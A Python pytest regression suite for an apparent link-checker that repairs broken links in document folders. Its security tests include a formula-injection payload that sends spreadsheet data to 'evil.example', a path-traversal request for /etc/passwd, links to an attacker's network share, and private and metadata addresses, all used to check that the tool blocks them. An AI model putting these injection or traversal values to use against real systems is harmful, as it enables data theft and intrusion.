"""Regression tests for lost fixes, offline scans, linked documents, JavaScript pages and private addresses.
No network needed.   Run:  python -m pytest -q"""
import datetime as dt
import sys
from pathlib import Path

import httpx
import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from pipeline.writeback import apply_changes, fixed_files
from pipeline.linkdb import LinkDB, VOLATILE
from pipeline import check as checkmod
from pipeline.check import Checker, classify, Fetch, kind_of, document_title_text
from pipeline.netguard import AddressGuard, BlockedAddress, ip_is_public
from pipeline.render import needs_js

A = "https://old.example.org/a"
B = "https://old.example.org/b"


def _item(doc, old, new):
    return {"doc_path": str(doc), "old_raw": old, "new_url": new, "key": old, "clickable": True, "location": "line 1"}


# ---------------------------------------------------------------- bug 1: same file name in two folders

def test_same_name_in_two_folders_both_kept(tmp_path):
    root = tmp_path / "docs"
    (root / "hr").mkdir(parents=True)
    (root / "it").mkdir()
    hr, it = root / "hr" / "policy.md", root / "it" / "policy.md"
    hr.write_text(f"HR [x]({A})\n", encoding="utf-8")
    it.write_text(f"IT [x]({A})\n", encoding="utf-8")
    run = tmp_path / "run"
    log = apply_changes(run, [_item(hr, A, "https://new/hr"), _item(it, A, "https://new/it")], root=root)
    assert [r["status"] for r in log] == ["applied", "applied"]
    assert fixed_files(run) == ["hr/policy.fixed.md", "it/policy.fixed.md"]
    assert "https://new/hr" in (run / "fixed" / "hr" / "policy.fixed.md").read_text()
    assert "https://new/it" in (run / "fixed" / "it" / "policy.fixed.md").read_text()
    assert (run / "backup" / "hr" / "policy.md").read_text().startswith("HR")
    assert (run / "backup" / "it" / "policy.md").read_text().startswith("IT")
    assert A in hr.read_text() and A in it.read_text()          # originals untouched


# ---------------------------------------------------------------- bug 2: second round of approvals

def test_second_round_keeps_the_first(tmp_path):
    root = tmp_path / "docs"
    root.mkdir()
    doc = root / "guide.md"
    doc.write_text(f"[a]({A}) and [b]({B})\n", encoding="utf-8")
    run = tmp_path / "run"
    apply_changes(run, [_item(doc, A, "https://new/a")], root=root)
    log = apply_changes(run, [_item(doc, B, "https://new/b")], root=root)
    assert log[0]["status"] == "applied"
    out = (run / "fixed" / "guide.fixed.md").read_text()
    assert "https://new/a" in out and "https://new/b" in out
    # changing your mind about A later: the newest approval wins, B stays fixed
    apply_changes(run, [_item(doc, A, "https://newer/a")], root=root)
    out = (run / "fixed" / "guide.fixed.md").read_text()
    assert "https://newer/a" in out and "https://new/b" in out and "https://new/a)" not in out


# ---------------------------------------------------------------- bug 3: lost connection

def test_network_failures_are_never_cached():
    for label in ("DNS_FAILURE", "CONNECTION_FAILURE", "TIMEOUT", "OFFLINE"):
        assert label in VOLATILE


def test_offline_is_not_called_dead(tmp_path, monkeypatch):
    ck = Checker(retries=0, use_wayback=False, connectivity_probes=("https://probe.invalid/",), offline_wait=0)

    def down(url, ua=None, max_hops=15):
        raise httpx.ConnectError("[Errno -3] Temporary failure in name resolution")
    monkeypatch.setattr(ck, "_fetch_once", down)
    monkeypatch.setattr(checkmod.httpx, "get", lambda *a, **k: (_ for _ in ()).throw(httpx.ConnectError("down")))
    r = classify(ck, A, A, "web")
    assert r.label == "OFFLINE" and r.group == "unknown"
    assert not ck._dead_hosts                                   # the site is not remembered as dead
    db = LinkDB(tmp_path / "lg.db")
    db.put_check(A, r.to_dict())
    assert db.get_check(A) is None                              # and the answer is not reused next scan


def test_dead_site_with_working_internet_is_dead(monkeypatch):
    ck = Checker(retries=0, use_wayback=False, connectivity_probes=("https://probe.example/",), offline_wait=0)

    def gone(url, ua=None, max_hops=15):
        raise httpx.ConnectError("[Errno -2] Name or service not known")
    monkeypatch.setattr(ck, "_fetch_once", gone)
    monkeypatch.setattr(checkmod.httpx, "get", lambda *a, **k: None)   # probe answers: we are online
    monkeypatch.setattr(checkmod.socket, "getaddrinfo", lambda *a, **k: (_ for _ in ()).throw(OSError("nx")))
    assert classify(ck, A, A, "web").label == "DNS_FAILURE"


def test_connection_comes_back_during_wait(monkeypatch):
    ck = Checker(retries=0, use_wayback=False, connectivity_probes=("https://probe.example/",), offline_wait=1)
    state = {"online": False}

    def fetch_once(url, ua=None, max_hops=15):
        if not state["online"]:
            raise httpx.ConnectError("[Errno -3] Temporary failure in name resolution")
        f = Fetch(url=url, final_url=url, status=200, chain=[[200, url]], title="Fine", text="x" * 3000,
                  content_type="text/html", kind="html")
        return f

    def probe(*a, **k):
        if not state["online"]:
            state["online"] = True          # the connection returns while we wait
            raise httpx.ConnectError("down")
    monkeypatch.setattr(ck, "_fetch_once", fetch_once)
    monkeypatch.setattr(checkmod.httpx, "get", probe)
    monkeypatch.setattr(checkmod.time, "sleep", lambda s: None)
    r = classify(ck, "https://example.org/", "https://example.org/", "web", light=True)
    assert r.label == "OK"


# ---------------------------------------------------------------- linked PDFs and other non-pages

def _pdf_bytes(text: str) -> bytes:
    import pymupdf
    doc = pymupdf.open()
    doc.new_page().insert_text((72, 72), text)
    doc.set_metadata({"title": "Annual Safety Report"})
    data = doc.tobytes()
    doc.close()
    return data


def test_linked_pdf_is_read_as_a_document():
    data = _pdf_bytes("Chapter one explains the fire drill procedure.")
    assert kind_of("application/pdf", "https://x/r.pdf", data[:8]) == "pdf"
    assert kind_of("application/octet-stream", "https://x/r", data[:8]) == "pdf"
    title, text = document_title_text(data, "pdf")
    assert title == "Annual Safety Report" and "fire drill" in text
    assert kind_of("image/png", "https://x/a.png", b"\x89PNG") == "binary"
    assert kind_of("text/html; charset=utf-8", "https://x/", b"<!doctype") == "html"


def test_fetch_reads_a_linked_pdf(monkeypatch):
    data = _pdf_bytes("The grading policy is described here in full.")

    def handler(request):
        return httpx.Response(200, headers={"content-type": "application/pdf"}, content=data)
    ck = Checker(retries=0, use_wayback=False, check_network=False)
    ck.client = httpx.Client(transport=httpx.MockTransport(handler))
    f = ck.fetch("https://files.example.org/policy.pdf")
    assert f.kind == "pdf" and f.title == "Annual Safety Report" and "grading policy" in f.text


# ---------------------------------------------------------------- JavaScript pages

SHELL = '<html><head><title>App</title><script src="/main.js"></script></head><body><div id="root"></div></body></html>'


def test_js_shell_detection():
    assert needs_js("html", 200, SHELL, "")
    assert not needs_js("html", 200, "<html><body>" + "words " * 300 + "</body></html>", "words " * 300)
    assert not needs_js("pdf", 200, SHELL, "")


def test_js_shell_without_browser_is_not_judged(monkeypatch):
    def handler(request):
        return httpx.Response(200, headers={"content-type": "text/html"}, content=SHELL.encode())
    ck = Checker(retries=0, use_wayback=False, check_network=False)
    ck.client = httpx.Client(transport=httpx.MockTransport(handler))
    r = classify(ck, "https://app.example.org/docs/page", "https://app.example.org/docs/page", "web")
    assert r.label == "BLOCKED" and "JavaScript" in r.rule      # never a false SOFT_404 from two empty shells


def test_js_shell_with_browser_uses_rendered_text(monkeypatch):
    from pipeline.render import Rendered

    class FakeRenderer:
        def render(self, url):
            if "docs/page" in url:
                return Rendered(True, title="Install guide", text="Step one: download the installer. " * 40,
                                final_url=url, status=200)
            return Rendered(True, title="Not found", text="Sorry, page not found", final_url=url, status=200)

    def handler(request):
        return httpx.Response(200, headers={"content-type": "text/html"}, content=SHELL.encode())
    ck = Checker(retries=0, use_wayback=False, check_network=False, renderer=FakeRenderer())
    ck.client = httpx.Client(transport=httpx.MockTransport(handler))
    good = classify(ck, "https://app.example.org/docs/page", "https://app.example.org/docs/page", "web")
    assert good.label == "OK" and good.title == "Install guide"
    bad = classify(ck, "https://app.example.org/docs/gone", "https://app.example.org/docs/gone", "web")
    assert bad.label == "SOFT_404"


# ---------------------------------------------------------------- private addresses on a shared server

def test_private_addresses_are_refused():
    import ipaddress
    for ip in ("127.0.0.1", "10.1.2.3", "172.16.0.9", "192.168.1.1", "169.254.169.254", "100.64.1.1", "::1",
               "fd00::1", "::ffff:10.0.0.1", "0.0.0.0"):
        assert not ip_is_public(ipaddress.ip_address(ip)), ip
    assert ip_is_public(ipaddress.ip_address("93.184.216.34"))
    g = AddressGuard()
    with pytest.raises(BlockedAddress):
        g.check_host("10.0.0.5")
    with pytest.raises(BlockedAddress):
        g.check_host("localhost")
    AddressGuard(allow_hosts=["localhost"]).check_host("localhost")
    AddressGuard(allow_cidrs=["10.0.0.0/8"]).check_host("10.0.0.5")


def test_guard_blocks_in_classify():
    ck = Checker(retries=0, use_wayback=False, check_network=False, guard=AddressGuard())
    r = classify(ck, "http://127.0.0.1:6379/", "http://127.0.0.1:6379/", "web")
    assert r.label == "BLOCKED" and "private" in r.rule


def test_guard_pins_the_checked_address(monkeypatch):
    """A name that is public when checked but private when connecting (DNS rebinding) is still refused,
    because the connection goes to the address that was checked, and every lookup is checked."""
    import socket
    answers = iter([[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 80))]])
    monkeypatch.setattr(socket, "getaddrinfo", lambda *a, **k: next(answers))
    g = AddressGuard()
    with pytest.raises(BlockedAddress):
        g.resolve_checked("rebind.example", 80)


# ---------------------------------------------------------------- replace the originals, and undo

def _applied_run(tmp_path):
    root = tmp_path / "docs"
    (root / "hr").mkdir(parents=True)
    (root / "it").mkdir()
    hr, it = root / "hr" / "policy.md", root / "it" / "policy.md"
    hr.write_text(f"HR [x]({A})\n", encoding="utf-8")
    it.write_text(f"IT [x]({A})\n", encoding="utf-8")
    run = tmp_path / "run"
    apply_changes(run, [_item(hr, A, "https://new/hr"), _item(it, A, "https://new/it")], root=root)
    return run, hr, it


def test_replace_and_undo(tmp_path):
    from pipeline.replace import overview, replace_originals, undo
    run, hr, it = _applied_run(tmp_path)
    assert {r["file"]: r["status"] for r in overview(run)} == {"hr/policy.md": "ready", "it/policy.md": "ready"}
    res = replace_originals(run, by="Asha")
    assert [r["status"] for r in res] == ["replaced", "replaced"]
    assert "https://new/hr" in hr.read_text() and "https://new/it" in it.read_text()
    assert not list(hr.parent.glob(".~linkguard-*"))                       # no temp files left behind
    assert {r["status"] for r in overview(run)} == {"replaced"}
    assert replace_originals(run, ["hr/policy.md"])[0]["status"] == "already replaced"
    res = undo(run, ["hr/policy.md"], by="Asha")
    assert res[0]["status"] == "restored" and hr.read_text() == f"HR [x]({A})\n"
    assert "https://new/it" in it.read_text()                               # the other file is still fixed
    log = (run / "replace_log.csv").read_text()
    assert log.count("replace,") == 2 and log.count("undo,") == 1
    at = dt.datetime.fromisoformat(overview(run)[0]["replaced_at"])         # readable from another time zone as well
    assert at.utcoffset() is not None and abs(dt.datetime.now(dt.timezone.utc) - at) < dt.timedelta(minutes=5)


def test_replace_skips_a_file_edited_after_the_scan(tmp_path):
    from pipeline.replace import overview, replace_originals
    run, hr, it = _applied_run(tmp_path)
    hr.write_text(f"HR [x]({A})\nA new paragraph someone added.\n", encoding="utf-8")
    assert {r["file"]: r["status"] for r in overview(run)}["hr/policy.md"] == "changed"
    res = {r["file"]: r["status"] for r in replace_originals(run)}
    assert "it/policy.md" in res and res["it/policy.md"] == "replaced"
    assert "hr/policy.md" not in res                                        # "all ready" leaves it alone
    res = replace_originals(run, ["hr/policy.md"])
    assert res[0]["status"].startswith("skipped: the original was edited")
    assert "A new paragraph" in hr.read_text()                              # their edit is kept


def test_undo_refuses_to_overwrite_later_edits_unless_forced(tmp_path):
    from pipeline.replace import replace_originals, undo
    run, hr, it = _applied_run(tmp_path)
    replace_originals(run)
    hr.write_text(hr.read_text() + "Edited after the fix.\n", encoding="utf-8")
    assert undo(run, ["hr/policy.md"])[0]["status"].startswith("skipped: the file was edited")
    assert undo(run, ["hr/policy.md"], force=True)[0]["status"] == "restored"
    assert hr.read_text() == f"HR [x]({A})\n"
    saved = list((run / "undo_saved" / "hr").glob("policy.md.*"))
    assert saved and "Edited after the fix." in saved[0].read_text()        # their version was kept


def test_new_approvals_after_replacing_can_be_pushed_again(tmp_path):
    from pipeline.replace import overview, replace_originals
    root = tmp_path / "docs"
    root.mkdir()
    doc = root / "guide.md"
    doc.write_text(f"[a]({A}) and [b]({B})\n", encoding="utf-8")
    run = tmp_path / "run"
    apply_changes(run, [_item(doc, A, "https://new/a")], root=root)
    replace_originals(run)
    apply_changes(run, [_item(doc, B, "https://new/b")], root=root)
    assert overview(run)[0]["status"] == "update"
    assert replace_originals(run)[0]["status"] == "updated"
    out = doc.read_text()
    assert "https://new/a" in out and "https://new/b" in out


def test_replace_api(tmp_path, monkeypatch):
    from fastapi.testclient import TestClient
    import server
    from pipeline.runner import Run
    run_dir, hr, it = _applied_run(tmp_path)
    (run_dir / "results.json").write_text('{"folder": "%s", "changes": []}' % str(tmp_path / "docs").replace("\\", "/"))
    monkeypatch.setitem(server.SETTINGS, "api_key", "")
    monkeypatch.setattr(server, "RUNS", tmp_path)
    server.runs.pop("run", None)
    c = TestClient(server.app)
    assert [f["status"] for f in c.get("/api/originals/run").json()["files"]] == ["ready", "ready"]
    r = c.post("/api/originals/run/replace", json={"files": ["it/policy.md"], "reviewer": "Asha"}).json()
    assert r["results"][0]["status"] == "replaced" and "https://new/it" in it.read_text()
    r = c.post("/api/originals/run/undo", json={"reviewer": "Asha"}).json()
    assert r["results"][0]["status"] == "restored" and A in it.read_text()
    assert c.get("/api/download/run/hr/policy.fixed.md").status_code == 200
    assert c.get("/api/download/run/backup/hr/policy.md").status_code == 404     # backups are not served
    assert c.get("/api/download/run/../../etc/passwd").status_code == 404


@pytest.mark.skipif(not __import__("os").environ.get("LINKGUARD_BROWSER"), reason="set LINKGUARD_BROWSER to a Chromium")
def test_real_browser_reads_a_javascript_page(tmp_path):
    """Optional: opens a local JavaScript-only page in real headless Chromium."""
    import http.server
    import threading
    from pipeline.render import Renderer, available
    if not available():
        pytest.skip("playwright not installed")
    page = (b"<html><head><title>App</title></head><body><div id='root'></div><script>"
            b"document.title='Install guide';document.getElementById('root').innerText="
            b"'Step one: download the installer. '.repeat(30);</script></body></html>")

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("content-type", "text/html")
            self.end_headers()
            self.wfile.write(page)

        def log_message(self, *a):
            pass
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    r = Renderer()
    try:
        out = r.render(f"http://127.0.0.1:{srv.server_port}/docs/install")
        assert out.ok, out.error
        assert out.title == "Install guide" and "download the installer" in out.text
        r.guard = AddressGuard()                       # a shared server never lets the browser open 127.0.0.1
        assert not r.render(f"http://127.0.0.1:{srv.server_port}/docs/install").ok
    finally:
        r.close()
        srv.shutdown()


# ---------------------------------------------------------------- relative links in different folders

def _scan(folder, out):
    from pipeline.runner import Run
    run = Run("r", folder, out, {"use_wayback": False, "private": True, "check_network": False},
              workers=2, verbose_limit=0)
    run._pipeline()
    return run


def test_same_relative_link_in_two_folders_is_two_links(tmp_path):
    docs = tmp_path / "docs"
    (docs / "a").mkdir(parents=True)
    (docs / "b").mkdir()
    (docs / "a" / "readme.md").write_text("See [setup](setup.md#install).\n", encoding="utf-8")
    (docs / "b" / "readme.md").write_text("See [setup](setup.md).\n", encoding="utf-8")
    (docs / "a" / "setup.md").write_text("ok", encoding="utf-8")       # a's target exists, b's does not
    st = _scan(docs, tmp_path / "out").state
    labels = {k: r["label"] for k, r in st["results"].items()}
    assert labels == {"file:a/setup.md": "OK", "file:b/setup.md": "LOCAL_MISSING"}


def test_approving_a_fix_does_not_touch_a_working_link_elsewhere(tmp_path):
    docs = tmp_path / "docs"
    (docs / "a").mkdir(parents=True)
    (docs / "b").mkdir()
    (docs / "guides").mkdir()
    (docs / "a" / "readme.md").write_text("See [setup](setup.md).\n", encoding="utf-8")
    (docs / "b" / "readme.md").write_text("See [setup](setup.md).\n", encoding="utf-8")
    (docs / "b" / "setup.md").write_text("ok", encoding="utf-8")       # only a's link is broken
    (docs / "guides" / "setup.md").write_text("moved here", encoding="utf-8")
    run = _scan(docs, tmp_path / "out")
    st = run.state
    assert st["results"]["file:a/setup.md"]["label"] == "LOCAL_MISSING"
    assert st["results"]["file:b/setup.md"]["label"] == "OK"
    log = run.apply([{"key": "file:a/setup.md", "url": "guides/setup.md"}])
    assert [r["file"] for r in log] == ["a/readme.md"]
    assert "(../guides/setup.md)" in (run.dir / "fixed" / "a" / "readme.fixed.md").read_text()
    assert not (run.dir / "fixed" / "b").exists()


def test_two_spellings_of_the_same_file_are_one_link(tmp_path):
    docs = tmp_path / "docs"
    (docs / "sub").mkdir(parents=True)
    (docs / "index.md").write_text("[form](form.md)\n", encoding="utf-8")
    (docs / "sub" / "page.md").write_text("[form](../form.md)\n", encoding="utf-8")
    st = _scan(docs, tmp_path / "out").state
    assert list(st["results"]) == ["file:form.md"] and st["counts"]["file:form.md"] == 2


def test_one_strange_address_does_not_stop_the_scan(tmp_path, monkeypatch):
    from pipeline import check, runner
    docs = tmp_path / "docs"
    docs.mkdir()
    (docs / "a.md").write_text("[x](http://[bad) [p](https://a.example:99999/x) [q](http://a.example:abc/) [ok](b.md) [z](c.md)")
    (docs / "b.md").write_text("nothing")
    real = check.classify

    def classify(ck, key, url, *a, **k):
        if url == "c.md":
            raise RuntimeError("a bug")
        return real(ck, key, url, *a, **k)
    monkeypatch.setattr(runner, "classify", classify)
    run = runner.Run("r", docs, tmp_path / "runs", dict(use_wayback=False, private=True, check_network=False))
    run._run()
    assert "error" not in run.state
    assert {r["url"]: r["label"] for r in run.state["results"].values()} == {
        "http://[bad": "INVALID_URL", "https://a.example:99999/x": "INVALID_URL", "http://a.example:abc/": "INVALID_URL",
        "b.md": "OK", "c.md": "NOT_CHECKED"}


# ---------------------------------------------------------------- same-name files, network shares

def test_several_files_with_the_same_name_is_never_auto(tmp_path):
    docs = tmp_path / "docs"
    for d in ("x", "y", "z"):
        (docs / d).mkdir(parents=True)
        (docs / d / "README.md").write_text(d, encoding="utf-8")
    (docs / "index.md").write_text("[read me](old/README.md)\n", encoding="utf-8")
    (docs / "other.md").write_text("[form](old/form-2021.pdf)\n", encoding="utf-8")
    (docs / "y" / "form-2021.pdf").write_bytes(b"%PDF-1.4")
    st = _scan(docs, tmp_path / "out").state
    rem = st["remedies"]["file:old/README.md"]
    assert rem["decision"] == "SUGGEST" and all(c["ambiguous"] for c in rem["candidates"])
    assert st["remedies"]["file:old/form-2021.pdf"]["decision"] == "AUTO"     # only one such file: still AUTO


def test_network_share_links_are_not_opened_on_a_shared_server(monkeypatch):
    opened = []
    monkeypatch.setattr(checkmod.Path, "exists", lambda self: opened.append(str(self)) or False)
    ck = Checker(use_wayback=False, check_network=False, guard=AddressGuard())
    for u in (r"\\attacker\share\x.docx", "file://attacker/share/x.docx", "//attacker/share/x"):
        r = classify(ck, u, u, "local_file", doc_dir="/docs")
        assert r.label == "BLOCKED" and "attacker" in r.rule
    assert opened == []
    ok = Checker(use_wayback=False, check_network=False, guard=AddressGuard(share_hosts=["files01"]))
    assert classify(ok, r"\\files01\docs\x.docx", r"\\files01\docs\x.docx", "local_file").label == "LOCAL_MISSING"


@pytest.mark.parametrize("url, path, host", [
    ("file:///D:/a%20b.docx", "D:/a b.docx", ""), ("file://localhost/D:/x", "D:/x", ""), ("file:///home/x", "/home/x", ""),
    ("file://files01/docs/x", "//files01/docs/x", "files01"), ("file:////files01/docs/x", "//files01/docs/x", "files01"),
    ("file://///files01/docs/x", "//files01/docs/x", "files01"), ("%5C%5Cfiles01%5Cdocs", r"\\files01\docs", "files01"),
    (r"file:///\\files01\docs", r"//files01\docs", "files01"), (r"/\files01\docs", r"/\files01\docs", "files01"),
    ("../a%20b.docx", "../a b.docx", ""), ("sub/a.docx", "sub/a.docx", "")])
def test_every_way_to_write_a_file_link(url, path, host):
    assert (checkmod.local_path(url), checkmod.share_host(url)) == (path, host)


def test_a_web_address_without_its_scheme_is_not_a_missing_file():
    from pipeline.extract import Document, make_occ

    def link(doc, raw):
        o = make_occ(Document(path=doc, name=doc, doc_type=""), "", raw, "", "", "", True)
        return o.link_type, o.url, o.key
    web = ("web", "https://cdn.example.com/a", "https://cdn.example.com/a")
    assert link("page.html", "//cdn.example.com/a") == link("notes.md", "//cdn.example.com/a") == web
    for doc, raw in (("page.html", "//files01/docs/x.docx"), ("plan.docx", "//files01.corp.example/docs/x.docx")):
        assert link(doc, raw) == ("local_file", raw, raw)          # Windows file servers


def test_a_document_cannot_plant_a_formula_in_the_reports(tmp_path):
    """Whoever writes a document must not be able to run something in the Excel of the person who opens the report."""
    import csv
    from openpyxl import load_workbook
    from pipeline.runner import Run
    docs = tmp_path / "docs"
    docs.mkdir()
    (docs / "a.md").write_text('[x](=HYPERLINK("http://evil.example/?"&A1) [y](<@SUM(1+1)|calc>) [z](<-1+1>)\n', encoding="utf-8")
    r = Run("r1", docs, tmp_path / "runs", {"check_network": False})
    r._run()
    book = load_workbook(r.dir / "link_report.xlsx")
    assert {ws.title: [c.data_type for row in ws.iter_rows(min_row=2) for c in row if str(c.value).startswith("=")]
            for ws in book} == {"All links": ["s"], "Review": ["s"]}
    r.apply([{"key": k, "url": "https://new.example/form"} for k in r.state["remedies"]], reviewer="=1+1")
    for name in ("all_links.csv", "change_log.csv"):
        with open(r.dir / name, encoding="utf-8", newline="") as f:
            cells = [c for row in csv.reader(f) for c in row]
        assert "'=HYPERLINK(\"http://evil.example/?\"&A1" in cells
        assert not [c for c in cells if c.startswith(("=", "+", "-", "@"))]
